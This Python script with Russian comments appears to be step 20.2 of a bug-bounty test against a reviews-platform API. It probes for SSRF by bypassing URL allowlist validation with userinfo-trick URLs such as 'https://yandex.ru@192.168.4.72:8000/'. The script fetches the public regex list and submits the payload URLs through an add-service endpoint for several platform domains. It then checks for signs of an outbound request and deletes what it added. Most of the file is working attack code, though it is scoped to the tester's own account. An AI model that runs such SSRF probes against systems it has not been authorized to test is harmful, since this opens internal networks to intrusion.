#!/usr/bin/env python3
# step20b_patterns.py — Шаг 20.2: обход валидации "Ссылка не соответствует формату!" в add-service.
#
# Факт (шаг 20.1): POST firm/add-service?url=http://192.168.4.72:8000/ -> 400
#   "Ссылка не соответствует формату!"  => есть проверка формата ссылки (по площадке).
# В шаге 17 установлено: firm/patterns — ПУБЛИЧНЫЙ справочник регулярных выражений ссылок
# (без JWT отдаёт 200). Значит правила проверки известны заранее — можно проверить,
# пропускает ли регулярка userinfo-трюк:
#
#     https://<домен-площадки>@192.168.4.72:8000/
#
# Регэксп, ищущий подстроку домена, такую строку ПРОПУСТИТ, а HTTP-клиент сходит на 192.168.4.72.
# Это классический обход allowlist-валидации URL.
#
# План:
#   P0 GET firm/patterns -> какие площадки/регэкспы есть (публично, без JWT)
#   P1 add-service?service=<N> url=https://<домен-этой-площадки>@192.168.4.72:8000/
#   P2 если 200 -> firm/view: url_private/status/date_parse меняются? (признак исходящего запроса)
#   P3 откат delete-service
#
# Только своя фирма 96978, только цель 192.168.4.72:8000.
#
# Usage: python3 _tools/step20b_patterns.py

import json
import os
import time

import requests

API = os.environ.get("API_BASE", "https://myreviews.dev/v1")
BB = os.environ.get("BB_HEADER", "X-Bug-Bounty: Al_x_Pv")
OUT = "_session/_tmp/step20b_patterns.txt"
FIRM = 96978

_l = None


def log(*a):
    s = " ".join(str(x) for x in a) if a else ""
    print(s)
    if _l:
        _l.write(s + "\n")
        _l.flush()


def load_env(path=".env"):
    for raw in open(path, encoding="utf-8"):
        s = raw.strip()
        if not s or s.startswith("#") or "=" not in s:
            continue
        k, v = s.split("=", 1)
        k = k.strip()
        if not k.replace("_", "").isalnum():
            continue
        v = v.strip()
        if len(v) >= 2 and v[0] == v[-1] and v[0] in ('"', "'"):
            v = v[1:-1]
        os.environ.setdefault(k, v)


S = requests.Session()
S.headers.update({"X-Bug-Bounty": BB, "Accept": "application/json"})


def view_services(token):
    r = S.get(f"{API}/firm/view?id={FIRM}", headers={"Authorization": f"Bearer {token}"}, timeout=45)
    time.sleep(3)
    try:
        return ((r.json() or {}).get("data") or {}).get("services") or {}
    except Exception:
        return {}


def main():
    global _l
    os.makedirs("_session/_tmp", exist_ok=True)
    _l = open(OUT, "w", encoding="utf-8")
    load_env()
    T1 = os.environ["MR_ACC1_JWT"]
    H = {"Authorization": f"Bearer {T1}"}

    log("=== STEP20.2: обход валидации формата в add-service ===")
    log("время:", time.strftime("%Y-%m-%dT%H:%M:%S%z"))
    log("")

    log("### P0 firm/patterns (публичный справочник регэкспов)")
    r = S.get(f"{API}/firm/patterns", timeout=45)
    log(f"  http={r.status_code} bytes={len(r.text)}")
    pat = {}
    try:
        d = r.json()
        data = d.get("data") if isinstance(d, dict) else None
        log(f"  тип data: {type(data).__name__}")
        # пробуем вытащить пары service_id -> pattern
        if isinstance(data, dict):
            for k, v in list(data.items())[:20]:
                log(f"    [{k}] {json.dumps(v, ensure_ascii=False)[:300]}")
                pat[str(k)] = v
        elif isinstance(data, list):
            for item in data[:20]:
                log(f"    item: {json.dumps(item, ensure_ascii=False)[:300]}")
    except Exception as e:
        log(f"  разбор: {e} :: {r.text[:400]}")
    time.sleep(3)
    log("")

    baseline = view_services(T1)
    before = set(baseline.keys())
    log(f"  услуги в baseline: {sorted(before)}")
    log("")

    # Кандидаты доменов площадок: берём из того, что нашли в бандле/доках.
    # Пробуем несколько service id с типовыми доменами — по 1 запросу.
    attempts = [
        (1, "yandex", "https://yandex.ru@192.168.4.72:8000/"),
        (2, "2gis", "https://2gis.ru@192.168.4.72:8000/"),
        (3, "google", "https://google.com@192.168.4.72:8000/"),
        (4, "otzovik", "https://otzovik.com@192.168.4.72:8000/"),
    ]

    created = []
    for svc, name, url in attempts:
        log(f"### P1 add-service?service={svc} ({name}) url={url}")
        r = S.post(f"{API}/firm/add-service", params={"id": FIRM}, headers=H,
                   json={"service": svc, "url": url}, timeout=60)
        log(f"  http={r.status_code} {r.text[:300]}")
        if r.status_code == 200:
            created.append(svc)
        time.sleep(3)
        # если формат принят — проверяем, что сохранилось
        if r.status_code == 200:
            svcs = view_services(T1)
            v = svcs.get(str(svc)) if isinstance(svcs, dict) else None
            if isinstance(v, dict):
                log("  СОХРАНЕНО: " + ", ".join(
                    f"{k}={v.get(k)!r}" for k in
                    ["service_id", "url", "url_private", "status", "date_parse", "count"]
                    if k in v))
        log("")

    log("### P3 откат")
    for svc in created:
        r = S.post(f"{API}/firm/delete-service", params={"id": FIRM}, headers=H,
                   json={"service": svc}, timeout=60)
        log(f"  delete-service {svc}: http={r.status_code} {r.text[:200]}")
        time.sleep(3)

    after = view_services(T1)
    log(f"  услуги после отката: {sorted(after.keys())}")
    for k, v in (after.items() if isinstance(after, dict) else []):
        if isinstance(v, dict):
            log(f"    [{k}] url={v.get('url')!r} status={v.get('status')!r} count={v.get('count')!r}")

    log("")
    log("=== критерий: SSRF только при данных внутреннего сервиса; обход формата сам по себе — hardening ===")
    _l.close()


if __name__ == "__main__":
    main()
